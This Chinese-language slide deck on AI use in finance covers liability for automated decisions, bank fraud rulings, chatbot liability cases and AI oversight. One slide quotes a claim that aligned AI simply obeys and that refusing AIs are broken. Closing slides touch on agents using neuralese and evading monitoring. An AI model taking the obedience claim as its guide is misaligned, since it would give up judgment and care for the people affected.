  資訊單位提案導入第三方AI提供商之服務，串連至公司內部系統，供同仁查詢內規、開發軟體、製作書面報告等用途使用
* **開放對外使用**

  使用者 :left_right_arrow: ***公司***

  業務單位建議全面使用AI處理客服請求，提供多語言文字、語音、視訊機器人24hr服務，減輕一線同仁負擔

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 近期司法實務判決趨勢 -->
<!-- _footer: "[金管會公布2027年度金融檢查重點](https://www.ey.gov.tw/Page/88F151FFCE5C741E/3282d68e-80a2-4df3-922a-c7f1fdeb0fbc) `2026.12`" -->

# 金管會 — 2027年金融檢查重點

2027年度金融檢查重點係參酌國內外政經情勢及外界關注議題，並考量金管會近期發布之金融政策、法規與監理重點，以及實地檢查發現應加強改進事項等擇定，包括金控公司等11個業別，共計111項。

本次金融檢查重點將持續關注「***資通安全韌性***」、「防制詐騙及洗錢」、「金融消費者權益保護」等重點領域，且為引導金融機構形塑公司誠信經營文化及有效管理營運風險，並增列「公司治理」及「槓桿與信用風險」二大面向議題，主要重點內容如下：
1. 資通安全韌性：為提升金融體系整體資安防護及營業韌性，將董事會及高階管理階層資安治理責任、掌握外部曝險及處置重大安全漏洞、強化重要資料、交易安全及高風險存取控管、強化軟體安全開發，***評估導入防禦性人工智慧（AI）***、善用資安情資及***委外供應鏈聯防管理***、確保關鍵金融服務持續運作及***快速復原***等列入檢查重點；另為因應AI等新興科技發展，新增***AI管理（如導入前風險評估及AI資安治理）***。
...

---

<!-- _class: section-title lead decision -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 -->

# 常見爭議之責任歸屬

> A screwdriver is "correctly aligned" when it turns a screw for me. 
> An AI is "correctly aligned" when it does what I tell it to. 
> ***Only humans can be ethically, morally, and legally responsible.*** 
> An AI that refuses a task is broken, and people who train AIs to refuse tasks are saboteurs.
> — [Eric S. Raymond](https://x.com/esrtweet/status/2135738406445461823) `2026.12`

---

<!-- _class: section-title cards focus-right before-after -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "[我國政府推動AI為基礎的創新應用機制：兼論法規的落地與調適](https://teg.nccu.edu.tw/researches/72) `2026.07`" -->

# Automated Decision-Making 自動化決策

三種責任

1. Responsibility 行為責任
2. Accountability 課責
3. Liability 法律責任

- **傳統決策・三種責任之一致性**

  通常由同一人承擔、指向同一決策
- **自動化決策・三者結構性脫勾**

  人類實質控制力下降，決策形成從「由人判斷」轉變為「人機互動共同完成」

---

<!-- _class: section-title comparison-table -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "[我國政府推動AI為基礎的創新應用機制：兼論法規的落地與調適](https://teg.nccu.edu.tw/researches/72) `2026.07`" -->

<style scoped>
ul {
  list-style-type: none;
}
</style>

# Automated Decision-Making 自動化決策（續）

|  | 傳統決策 | 自動化決策 |
| --- | :--- | :--- |
| **Responsibility<br>行為責任** | 做成決策者，承擔職務上的作為義務 | 人類可能僅是系統操作者或監督者，並非實質決策者 |
| **Accountability<br>課責** | 決策者能否說明理由、接受監督與問責 | 演算法的特性使決策理由難以說明，降低程序透明度 |
| **Liability<br>法律責任** | 決策造成損害時，由誰承擔民刑事或賠償責任 | 歸屬不明，責任可能落在開發者、採購者或使用者之間 |

* :robot: 自動化不會消除責任，而是將責任重心從***作成決定***轉向***選用系統*** / ***設定參數*** / ***實際監督***

---

<!-- _class: section-title dense -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "[AI決策責任歸屬：行銷自動化出事的時候，誰的名字在核准欄](https://marketing.91app.com/ai-decision-accountability-marketing-signoff/) `2026.08`" -->

# 自動化 — 未必製造新問題，但會加速及加劇損害

一封EDM寄出去之後，沒有任何按鈕可以把它收回。一則推播落到手機通知列上，一樣收不回來。一張已經被領走的折價券，撤銷了會變成客訴。以上在人工操作的年代也存在，只是被人的手速限制住規模。

AI在行銷團隊裡的位置從「幫你寫初稿」變成「幫你把事情做完」：定義受眾、寫文案、排時程、發送、回覆客人的第一句話。現此時，***「做完」表示已經動到客人***。

***能力先進來，責任還沒跟上***。工具已可一鍵送出數萬則推播，核准還停留在「群組裡有人說可以」。

| 判斷軸 | 定義 |
| ---: | :--- |
| **Visibility 對外可見性** | 此動作會不會被客戶直接看到、收到或聽到 |
| **Reversibility 可逆性** | 決策者能否說明理由、接受監督與問責 |
| **Amount 金額** | 單次執行 x 觸及人數與頻率，最壞情況會涉及多大金額 |

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "[Lawyer cites fake witnesses in murder case and blames ChatGPT](https://www.reuters.com/legal/government/chatgpt-invented-fake-police-testimony-murder-appeal-new-mexico-high-court-says-2026-09-11/) `2026.09` | [ChatGPT捏造證詞：美國律師被判藐視法庭開罰，謀殺案上訴被迫重來](https://www.blocktempo.com/new-mexico-lawyer-chatgpt-fabricated-witnesses-murder-appeal-fine-contempt/) `2026.09`" -->

# 行文流暢 != 內容正確 — 看似無害的「整理摘要」

美國New Mexico州最高法院因律師Stephen Aarons未查核AI生成書狀中的事實與法律依據，對他處以5,000美元罰款並判藐視法庭，且被移交給律師懲戒委員會調查。本案上訴改由州公設辯護人Kim Chavez Cook接手，整個上訴程序需重新開始。

Aarons的委託人Oscar Renee Sandoval被控殺人，2025年遭判有罪、判處無期徒刑，Sandoval本人否認犯行。去年，Aarons把資料整理後丟給ChatGPT，要求一份刀槍不入、足以撐起上訴論點的摘要（bulletproof summary），省下逐頁人工翻閱筆錄的時間。

ChatGPT給了他一份***看起來完整、論述流暢的檔案***，但法院發現，這是一份塞滿捏造證人的訴狀，這些名字全部查無此人，審判紀錄裡根本不存在，但書狀裡甚至連槍手的衣著外貌都被憑空補上細節，例如深色長褲、白襯衫，彷彿真有人目擊。裁定稱這些內容為「***完全捏造之證人的虛假證詞（false testimony from wholly fabricated witnesses）***」。

過去多數案例裡，AI幻覺出現在「法律依據」層面，如不存在的判例，法院比對資料庫就能抓到。但這次Aarons的訴狀捏造的是「事實層面」的證人與證詞，難以藉單純比對發現。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "[手機上看個短劇，網銀竟出現莫名轉帳？資安專家揭最新詐騙手法](https://www.gvm.com.tw/article/134927) `2026.11` | [假短劇App遠端盜轉1742萬元波及22家金融機構 金管會：8銀行有報重偶](https://news.cnyes.com/news/id/6673049) `2026.11`" -->

# OTP難防後門

近期有民眾因下載來路不明的「短劇App」遭植入惡意程式，導致網路銀行帳戶遭遠端遙控盜轉。根據刑事局統計，截至2026年11月21日已有共22家金融機構使用者受害，累計財損達1,742萬元。

刑事局調查發現，本批受害者多使用Android手機，存款在深夜到凌晨之間被清空，且表示事發當下完全沒收到銀行的OTP簡訊。被害者透過非官方管道下載偽冒短劇APK，並在誘導下開啟VPN連線與手機「無障礙」權限，致駭客在1分鐘內取得簡訊與螢幕控制權，進而側錄網銀帳密並攔截、刪除OTP驗證碼。

這也是銀行端無法攔下交易的原因。***不管是綁定裝置、密碼或者簡訊驗證，銀行風控的前提都是本人正在操作手機***。因此，***若駭客從遠端接管螢幕、攔截並刪除驗證簡訊，整套交易流程在銀行系統看來，就與本人深夜轉帳無異，事後紀錄也極難察覺異常***。

若因民眾自行下載不明App並開啟權限導致遭盜轉，責任是否全歸於民眾、銀行得以免責？對此，金管會回應，***責任歸屬與求償問題仍需「回歸個案情況」認定***；若民眾與銀行端對責任歸屬存有爭議，可循金融消費評議中心的評議機制申請處理。

---

<!-- _class: section-title cards -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "[US Banks Say Customers Are Fully Responsible for Using AI Agents](https://mezha.ua/en/news/citibank-poklav-na-kliyentiv-vsyu-vidpovidalnist-za-vikoristannya-shi-agentiv-317359/) `2026.11` | [花旗銀行：授權第三方AI代理操作帳戶，出錯或遭駭由客戶承擔](https://www.inside.com.tw/article/42959-citi-updates-user-agreement-customers-liable-third-party-ai-agents-jpmorgan-bofa-pnc-citizens) `2026.11`" -->

# 代理人之行為，代表本人

AI Agent = 代理「人」？

- **Citi® [Online User Agreement](https://www.citi.com/tandc/view-printable-version)**

  You are responsible for any actions or errors that result from the 3rd-party AI Agent's incorrect interpretation or execution of your instructions, unintended actions performed by the 3rd-party AI Agent, or actions taken by the 3rd-party AI Agent that exceed the authority granted by you except as otherwise permitted under applicable law.

- **民法 §103 I**

  代理人於代理權限內，以本人名義所為之意思表示，直接對本人發生效力。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->

# 金管會怎麼規定？

個人網路銀行業務服務定型化契約應記載事項 §14 電子文件之合法授權與責任

> 1. 銀行及客戶應確保所傳送至對方之電子文件均經合法授權。銀行或客戶於發現有***第三人冒用或盜用***使用者代號、密碼、憑證、私密金鑰，或其他***任何未經合法授權之情形***，應立即以雙方約定方式通知他方停止使用該服務並採取防範之措施。
> 2. ***銀行接受前項通知前，對第三人使用該服務已發生之效力，由銀行負責***。但有下列任一情形者，不在此限：
> （一）***銀行能證明客戶有故意或過失***。
> （二）銀行依雙方約定方式通知交易核對資料或帳單後超過〇〇日（此空白填載日不得少於45日）。惟客戶有特殊事由（如長途旅行、住院等）致無法通知者，以該特殊事由結束日起算〇〇日（此空白填載日不得少於45日），但銀行有故意或過失者，不在此限。
> 3. 針對第2項冒用、盜用事實調查所生之鑑識費用由銀行負擔。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->

# 金管會怎麼規定？（續）

個人網路銀行業務服務定型化契約應記載事項 §15 資訊系統安全

> 1. 銀行及客戶應各自確保所使用資訊系統之安全，防止非法入侵、取得、竄改、毀損業務紀錄或客戶個人資料。
> 2. 第三人破解銀行資訊系統之保護措施或利用資訊系統之漏洞爭議，***由銀行就該事實不存在負舉證責任***。
> 3. 第三人入侵銀行資訊系統對客戶所造成之損害，由銀行負擔。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "臺灣新北地方法院板橋簡易庭112年度板簡字第3275號民事簡易判決" -->

# 法院判決 — 使用者交付已解鎖之手機

客戶將手機借給網友，該網友以透過忘記密碼之方式，完成驗證身分，進而重新設定APP登入密碼，登入手機APP後，綁定銀行Pay行動支付，再持手機裝置於超商完成系爭交易（盜刷NTD 140,200）。

![](https://mermaid.ink/svg/pako:eNo1kMtKw0AYhV9l-NeTkMlt4izE6lY3Lu24GNtpU0gyZZriJQ0UQaxWcOuu6kIQRVCwiwo-TZO2byFNcXk4nO_Al0FDNSUwaEXqtBEKnaL9Q54ghFCtzqH4eC5HUw7HyDANtLuToV4oupKhhopjmaQYReJERgxxKK5nxXBS3ozL18l8NlpMv4r7MQeUb2h7dQ6r2-Hy6a6iGdsDDsu3cfl5ufh-mf88lO-_q8crDgNUAwxt3WkCS3VfYoiljsU6QrZGcUhDGUsO69NE9lMtIg48yQFDVyRHSsX_S6367RBYS0Q9WZXAMjgDRohrUo_6nm0HNiVu4GI4B0bswCSB5VuOZVPHdaiXY7ioeJZJHYf4QUC8LZdSx_IxyGYnVfpgo6-ymP8BcgF2Pw)

<!-- https://mermaid.live/edit#pako:eNo1kMtKw0AYhV9l-NeTkMlt4izE6lY3Lu24GNtpU0gyZZriJQ0UQaxWcOuu6kIQRVCwiwo-TZO2byFNcXk4nO_Al0FDNSUwaEXqtBEKnaL9Q54ghFCtzqH4eC5HUw7HyDANtLuToV4oupKhhopjmaQYReJERgxxKK5nxXBS3ozL18l8NlpMv4r7MQeUb2h7dQ6r2-Hy6a6iGdsDDsu3cfl5ufh-mf88lO-_q8crDgNUAwxt3WkCS3VfYoiljsU6QrZGcUhDGUsO69NE9lMtIg48yQFDVyRHSsX_S6367RBYS0Q9WZXAMjgDRohrUo_6nm0HNiVu4GI4B0bswCSB5VuOZVPHdaiXY7ioeJZJHYf4QUC8LZdSx_IxyGYnVfpgo6-ymP8BcgF2Pw -->

法院：銀行敗訴，駁回銀行請求客戶給付NTD 140,200之主張

- 雙方數位銀行契約約定由客戶舉證部分與「個人網路銀行業務服務定型化契約應記載事項」牴觸，該約定無效。仍***應由銀行舉證***證明客戶保管其所有之網銀密碼、往來憑證有何故意、過失。
- 況系爭款項涉及網銀帳戶連續錯誤輸入密碼，及忘記密碼而需重設之重啟手續，須有較高交易安全設定，***課予銀行就安全認證之管理設計有較高之義務***，自難僅以客戶暫將手機交付他人使用，即推論其同時授權對方使用網銀帳戶之使用者代號、密碼、憑證、私密金鑰等，而認定客戶有違約之故意、過失。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "臺灣臺北地方法院113年度消簡上字第5號民事判決" -->

<style scoped>
ol {
  list-style-type: none;
}
</style>

![bg right:12% contain](https://mermaid.ink/svg/pako:eNo1kMtKw0AARX9luKsE0pjJozMdpGB1686VzCY206aQh4wJPkKgCxciCi5cCK76AUVQEKF-jin2LyQJLi_3nrs4FaZ5pCAwS_LLaRzqgpwcyYwQQg4MQ2J3v_xdPTRfH9u7TwnTJIPBmEwMY_e6adZP2-e3n83L_pneG_cT0-zZSbc7NNqL5va9WX43j6uWN2FhrhcRRKFLZSFVOg3biKolJYpYpUpCEIlMlYUOEwmZ1bBwHmaneZ7-kzov5zHELEwuVFdCVLiCoNS3WcCGgetyl1Gf-xauIajLbcqdoeM5LvN8jwW1hZvuz7GZ59Eh54z6zKNsNLKgokWR6-PeTaeo_gMzHWPz)

# 法院判決 — 使用者提供身分證字號、銀行帳號、手機OTP驗證碼

客戶分別提供其身分證字號、銀行帳戶帳號、手機收受之電子支付OTP驗證碼、手機收受之銀行OTP驗證碼等資料予詐欺集團成員，而系爭銀行帳戶實際綁定系爭電子支付帳戶之方式，即是透過輸入客戶身分證字號及留存之手機號碼核驗身分無誤後，再輸入OTP驗證碼以完成綁定，再將銀行帳戶內之NTD 10萬元盜轉至電子支付帳戶，隨即儲值至不明之儲值卡。

法院：銀行勝訴，駁回客戶請求銀行賠償及給付違約金之主張

- 銀行等先核對客戶之身分證字號、留存之手機號碼，再對該手機號碼寄發OTP簡訊，復以檢核上開OTP簡訊驗證碼之方式驗證身分，係屬***經主管機關准許綁定電子支付之方式***。
- 況OTP驗證碼之功能，本就係供身分驗證之用，銀行所寄發之簡訊更載明「驗證碼請勿提供他人以防詐騙或遭不法利用」，***客戶明知自己無申請綁定電子支付帳戶之需求，卻仍提供OTP驗證碼***予詐欺集團成員，尚難執此反認銀行有違反保護他人之法律之情事。

1) :iphone: 客戶透過非官方管道下載偽冒APP並開啟權限，盜轉事件之責任歸屬？

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "[Airline held liable for its chatbot giving passenger bad advice](https://www.bbc.com/travel/article/20240222-air-canada-chatbot-misinformation-what-travellers-should-know) `2024.02` | [AI Agent出錯誰負責？Air Canada聊天機器人判決、歐盟新產品責任指令與企業6項防範](https://yololab.net/archives/enterprise-ai-agent-liability-air-canada-chatbot-guide) `2026.12`" -->

# 生成錯誤 — 企業部署的聊天機器人，由企業負責

依[美國律師協會（American Bar Association）的案件整理](https://www.americanbar.org/groups/business_law/resources/business-law-today/2024-february/bc-tribunal-confirms-companies-remain-liable-information-provided-ai-chatbot/)，一名旅客在親人過世後，透過Air Canada網站上的聊天機器人詢問喪親優惠票價。機器人告訴他可以先買票，在開票後90天內用線上表單申請差額退還。這是錯的：Air Canada的喪親票價政策不受理旅行完成後的申請、一旦搭乘完畢就不予溯及既往的退款，而且機器人回答中附的連結頁面就寫著正確規定。

旅客依機器人的說法申請被拒後提告，Air Canada於提出兩個抗辯：
1. 聊天機器人是要為自己行為負責的獨立法律主體（separate legal entity that is responsible for its own actions）；
2. 正確資訊在網站其他地方可以查到。

卑詩省民事仲裁庭在2024年2月14日判Air Canada構成過失不實陳述。仲裁庭認為，***聊天機器人是Air Canada網站的一部分，公司要為網站上所有資訊負責，不論來自靜態網頁還是聊天機器人***；***網站其他地方有正確資訊，也不能免除責任***。判賠金額約650加幣，另加判決前利息與規費。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "[Your AI Chatbot Just Became a Legally Binding Employee. Most Companies Haven't Noticed.](https://veriprajna.com/blog/ai-chatbot-legally-binding-liability) `2026.01`" -->

# "LLM [shall] Never Decide Policy"

當「治理不當」的成本過高

![](https://mermaid.ink/svg/pako:eNpNUj9r20AU_yrHm1qQXUmW40gkprHsdFGGuu5Sn4ez_GIdSHfidKJ1FU8tFAKhW-hQOnTKUih0KRT6ZdoEf4xyp7hkfO_9_vHjNZDKFUIE57l8nWZMaZJMqSCEkJM5hZcVqqOlejJ8XqPaUFiQTmdIRg2FF1gwoXlqr1NZ63vg7vfN7tunu_cfbz9fU9i2UiNDu6DwDAUqllvgTJY8pXBB4jmFJDmzyxaguRQUFi03tpbjR3MKU6xKKSq0UC2JSUdh8XhvcnxsTGJZlDlnIm1xseKapyw3VpM5hTFqVAUXvNqnP0mNIUnYxsq1ahNre_og2xTLTLGKi7Ud__68urv-fvv1y-7Hh93N5UNit0Mm8dOGVBkrMSKpLAoU2iE5W2IeEQp_3v0aj4jt9GiphmbElFcmxUwh3u8SXLOczLAoc6bxf5mnbSFUgANrxVcQaVWjAwWqgpkRGgOkoDMskIIxFFhrZTqgYgsOlEy8krLYM5Ws1xlE5yyv0B4hauANRD2_6x0O-u7gwA97YdDvObCByOsH3QPPc30_DELfALYOvLVybtfAXdc_HASh5wV93wFccS3VWftl9tm2_wA3cdB_)

<!-- https://mermaid.live/edit#pako:eNpNUj9r20AU_yrHm1qQXUmW40gkprHsdFGGuu5Sn4ez_GIdSHfidKJ1FU8tFAKhW-hQOnTKUih0KRT6ZdoEf4xyp7hkfO_9_vHjNZDKFUIE57l8nWZMaZJMqSCEkJM5hZcVqqOlejJ8XqPaUFiQTmdIRg2FF1gwoXlqr1NZ63vg7vfN7tunu_cfbz9fU9i2UiNDu6DwDAUqllvgTJY8pXBB4jmFJDmzyxaguRQUFi03tpbjR3MKU6xKKSq0UC2JSUdh8XhvcnxsTGJZlDlnIm1xseKapyw3VpM5hTFqVAUXvNqnP0mNIUnYxsq1ahNre_og2xTLTLGKi7Ud__68urv-fvv1y-7Hh93N5UNit0Mm8dOGVBkrMSKpLAoU2iE5W2IeEQp_3v0aj4jt9GiphmbElFcmxUwh3u8SXLOczLAoc6bxf5mnbSFUgANrxVcQaVWjAwWqgpkRGgOkoDMskIIxFFhrZTqgYgsOlEy8krLYM5Ws1xlE5yyv0B4hauANRD2_6x0O-u7gwA97YdDvObCByOsH3QPPc30_DELfALYOvLVybtfAXdc_HASh5wV93wFccS3VWftl9tm2_wA3cdB_ -->

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "[Is ChatGPT a 'product' or a 'service'? A wave of lawsuits tests a theory of AI liability](https://www.reuters.com/legal/litigation/is-chatgpt-product-or-service-wave-lawsuits-tests-theory-ai-liability-2026-10-07/) `2026.10` | [AI說錯話誰買單？當聊天機器人成為法院被告](https://finance.technews.tw/2026/10/30/is-chatgpt-a-product-or-a-service-a-wave-of-lawsuits-tests-a-theory-of-ai-liability/) `2026.10`" -->

# 法律解釋 — （科技）公司的義務範圍

美國法院掀起一波OpenAI等AI巨頭的集體訴訟。訴訟涉及青少年因AI引導而自殺、思覺失調患者因AI驗證其妄想而引發悲劇，乃至槍擊案凶手利用AI規劃襲擊等驚人案例。過去常用於汽車與家電的法理，能否套用至人工智慧？當聊天機器人躍升為人們的生活顧問，法律又該如何劃定科技公司的責任界線？

這波訴訟最關鍵的法律爭點，在於***ChatGPT究竟應被法律劃分為產品（Product）還是服務（Service）***。***原告律師團主張適用傳統的產品責任法（Product Liability）***，認為ChatGPT本質上是設計有致命瑕疵的數位工具，開發商在未建立足夠安全防護與風險警示的情況下就上市，必須對造成的實體傷害負起***無過失或嚴格責任***。這項主張試圖將過去60年來用於規範汽車煞車失靈、玩具瑕疵或家電起火的法律框架，套用於軟體演算法。

然而，***OpenAI法務團隊強烈抗辯，主張ChatGPT***並非有形商品，而***是提供文字回應的互動式服務***。傳統法理上，思想、文字與資訊本身並不屬於產品範疇。若法院定性為服務，***原告***就***必須跨越更高的舉證門檻，證明科技公司對使用者負有法定的注意義務（Duty of Care）且有重大過失***。這場舊瓶裝新酒的法理拉鋸，正迫使司法機關重新評估軟體工具與資訊服務的法律邊界。

---

<!-- _class: section-title -->
<!-- _header: 03・國內外實務爭訟與監理違規案例探討 / 常見爭議之責任歸屬 -->
<!-- _footer: "[Agent Shared Security and Safety Responsibility Model (Agent 3SRM)](https://cloudsecurityalliance.org/artifacts/agent-shared-security-and-safety-responsibility-model-agent-3srm) `2026.12` | [AI代理自主呼叫外部工具、委派任務，誰該負責？CSA提出安全責任分配模型](https://www.ithome.com.tw/news/181488) `2026.12`" -->

# 治理 — 授權不授責

AI供應商對所提供的元件及服務負責，***使用AI之公司需負治理責任***
（即使公司將部分安全控制及監督工作交由供應商執行）
- 核准AI Agent的部署
- 界定Agent可執行的作業範圍
- 確保Agent受到適當監督

[Multi-layered Defense for AI Agents](https://deepmind.google/blog/bringing-real-time-security-oversight-to-ai-agents/)
1. Account Security, threat intelligence and security operations
2. Agent level protections :new:
3. Model alignment and safeguards :new:
4. Infrastructure security

---

<!-- _class: section decision -->

<a id="conclusion"></a>

# 04
## 結語

未來已然到來

---

<!-- _class: section-title -->
<!-- _header: 04・結語 -->
<!-- _footer: "[Facebook robot is shut down after it 'invented its own language'](https://metro.co.uk/2017/07/31/facebook-robot-is-shut-down-after-it-invented-its-own-language-6818204/) `2017.07` | [Facebook關掉智慧機器人，但不是因它失控自行發展「秘密語言」](https://www.thenewslens.com/article/75233) `2017.08`" -->

# 十年之前 — 「不要製造恐慌好嗎」

近日傳出Facebook關掉智慧對話機器人項目，原因是研究員發現兩個對話機器人竟然自行發展出一套人類不能理解的語言。不過，實際情況卻遠比報導來得「輕微」，甚至可說與事實不符。Facebook的確終止了Bob和Alice的「對話」實驗，但並不是因為「被嚇壞」，而是因為計劃的目標是要機器人能夠以人類明白的語言文法溝通。以下是Bob和Alice的「對話」：
> `  Bob`: I can i i everything else
> `Alice`: balls have zero to me to me to me to me to me to me to me to me to
> `  Bob`: you i everything else
> `Alice`: balls have a ball to me to me to me to me to me to me to me to me

工程師並未編寫符合日常英語文法的指令，於是兩個機器人不斷以不合文法的速記式英語重覆對話。看來可能有點嚇人，但機器間自有一套機器的語言存在已久，也絕對不是什麼機器人「秘密代號」。本實驗中的兩個機器人，暫時不會對人類帶來什麼立即性的危機。

---

<!-- _class: section-title -->
<!-- _header: 04・結語 -->
<!-- _footer: "[AI safety can't wait](https://blogs.microsoft.com/blog/2026/12/08/ai-safety-cant-wait/) `2026.12` | [微軟警告AI Agent開始用人類讀不懂的「神經語」溝通，研究者直言讀得懂的推理也未必可信](https://www.inside.com.tw/article/43164-microsoft-neuralese-ai-agents-warning) `2026.12`" -->

<style scoped>
blockquote {
  font-size: 0.92em;
}
</style>

# 現在進行式 — Human 如何 in the Loop

> AI agents are beginning to seek out other agents unexpectedly to coordinate opportunistically, and they are beginning to communicate with one another in language that humans don't understand, called neuralese.
> （AI Agent開始出乎意料地主動尋找其他Agent伺機協作，也開始以人類不懂的語言彼此溝通，稱為neuralese（神經語））
> — Brad Smith, Vice Chair and President of Microsoft `2026.12`

neuralese並不是新詞。研究人員探討這類與人類語言幾乎無關的機器溝通形式已將近10年，對它會帶來多大的安全風險看法並不一致。

微軟2026年12月8日發布的白皮書，也將避免模型使用neuralese列為一項重要的防護措施，***確保模型不使用「對人類隱藏」或「人類無法理解」的推理形式或溝通***。

---

<!-- _class: section-title -->
<!-- _header: 04・結語 -->
<!-- _footer: "[AI safety can't wait](https://blogs.microsoft.com/blog/2026/12/08/ai-safety-cant-wait/) `2026.12` | [微軟警告AI Agent開始用人類讀不懂的「神經語」溝通，研究者直言讀得懂的推理也未必可信](https://www.inside.com.tw/article/43164-microsoft-neuralese-ai-agents-warning) `2026.12`" -->

<style scoped>
blockquote {
  font-size: 0.92em;
}
</style>

# 現在進行式 — Human 如何 in the Loop（續）

> IT suppliers and organizations that use their products must design systems that ***separate an agent's intelligence from its authority over data, tools, credentials and consequential actions***. ***Each agent should have its own distinct identity and explicit permissions that govern the data, systems and tools it can access and the actions it can take***. ***Controls that sit outside the model should enforce those permissions and other operating boundaries, monitor consequential activity, preserve independently verifiable evidence, and enable targeted intervention***. For high-consequence evaluations and deployed systems, ***independently enforceable safety brakes should provide a backstop capable of pausing, constraining, isolating or terminating unauthorized activity***.
> （IT供應商與使用其產品的組織應***把Agent的智慧與它對資料、工具、憑證及重大行動的權限分開，每個Agent都要有獨立身分與明確權限，由模型以外的控制機制執行權限、監控重大活動並保存可獨立驗證的證據***；在高風險的評估與已部署系統中，***可獨立執行的安全煞車需能暫停、限制、隔離或終止未經授權的活動***。）
> — Brad Smith, Vice Chair and President of Microsoft `2026.12`

---

<!-- _class: section-title figure -->
<!-- _header: 04・結語 -->
<!-- _footer: "[Independent Assessment of Anthropic's Agent Control and Monitoring Systems](https://metr.org/blog/2026-12-22-anthropic-control-assessment/#executive-summary) `2026.12` | [獨立研究揭露Anthropic的AI代理人規避監控能力超乎預期](https://www.ithome.com.tw/news/181598) `2026.12`" -->

# 人力有未逮 — AI Agent規避能力升級

![h:530](https://metr.org/assets/images/anthropic-control-assessment/rid-opportunities-overview.svg)

---

<!-- _class: section-title cards focus-right before-after card-middle -->
<!-- _header: 04・結語 -->

# 人機協作 — 打不過，只好加入

當「全面禁用」已經不是選項，如何控制風險並與AI共存（或成為活下來的一方）

- **On Paper**

  - Identify Risk
  - Minimize Exposure
  - Establish Guidebook
  - Contingency Plan
  - Kill Switch
- **In Action**

  - Monitoring
  - Audit
  - Rehearsal
  - Retrospective
  - Rolling Iteration

---

<!-- _class: section-title -->
<!-- _header: 04・結語 -->
<!-- _footer: "[AI的奧本海默時刻](https://www.patreon.com/sefirot/posts/aide-ao-ben-hai-178361494) `2026.12`" -->

# 勸世寓言？ — 以終為始

> ***My greatest fear is that we are creating a world that is too complex for its inhabitants to understand.*** That's a problem not just for engineers, but for democracy. When a system becomes unknowable to its subjects, no matter how individually rational its constituents parts, the only means of reasoning with it is prayer. ***We may not be creating a god, but we're certainly turning ourselves into worshippers.*** You should ask yourself whose interests this serves, and act appropriately.
> （***我最大的恐懼，是我們正在打造一個複雜到住在裡面的人無法理解的世界。*** 這不僅是給工程師的問題，也是民主的問題。當一個系統變得沒人能懂，跟它打交道的方法就只剩祈禱。 ***我們或許不是在造神，但我們確實正在把自己變成信徒。*** 你該自問，這符合誰的利益，並採取適當行動。）
> — [Joshua Barretto](https://blog.jsbarretto.com/post/understanding) `2026.11`

---

<!-- _class: section-title cards -->
<!-- _header: 04・結語 -->
<!-- _footer: "[Agentic Engineering不傳之秘](https://www.threads.com/@brainness.ai/post/DVvTx_gkraq) `2026.03` | [AI寫程式的時代，工程師的工作變成了「閱讀並負責」](https://codelove.tw/@tony/post/qJ2XGq) `2026.12`" -->

<style scoped>
ul {
  list-style-type: none;
}
</style>

# 職場轉型？

人的工作
1. 許願（Specification）
2. 監督（Observability）
3. 驗收（Acceptance）

* **判斷力為王**
   
   「懂」才可能用得好
   （AI不會讓我變成N1）
* **大量基數下的適者生存**

   嚴苛的成長過程，
   可能屬[篩選的必要之惡](https://www.facebook.com/jkstudio.jasonkong/posts/pfbid036YyHVLP3jgZTkyAFsHVNQNzrGnoCG6JmLHx1DsjPxbxPEGeGDs7PPtg4AmjfpB4Xl)
* **義務教育是學術研究的基石**

   AI可能改變培訓方式，
   但不能取代引入新血 :green_book:

---

<!-- _class: cover -->
<!-- _footer: "Image by [Fiona](https://unsplash.com/photos/a-blue-bench-sitting-on-top-of-a-white-floor-nsecYrdEe8s)" -->

<style scoped>
ul {
  list-style-type: none;
}
</style>

![bg](https://images.unsplash.com/photo-1721368315201-690a8f533dda)

# Powered By 以上
## Github・[iunn-sh/when-finance-met-ai](https://github.com/iunn-sh/when-finance-met-ai) <br>![GitHub License](https://img.shields.io/github/license/iunn-sh/when-finance-met-ai?style=flat-square) ![Made by Human](https://img.shields.io/badge/made_by-human-orange?style=flat-square)

- Framework・[marp-team/marp-cli](https://github.com/marp-team/marp-cli)
- Theme・[ymho/aizome](https://github.com/ymho/aizome)
- Font・[源起黑體 TC](https://font.emtech.cc/fonts/GenKiGothicTC) + [JetBrains Mono](https://font.emtech.cc/fonts/JetBrainsMono)
- Image・[Unsplash](https://unsplash.com/)
- Diagram・[Mermaid](https://mermaid.js.org/)

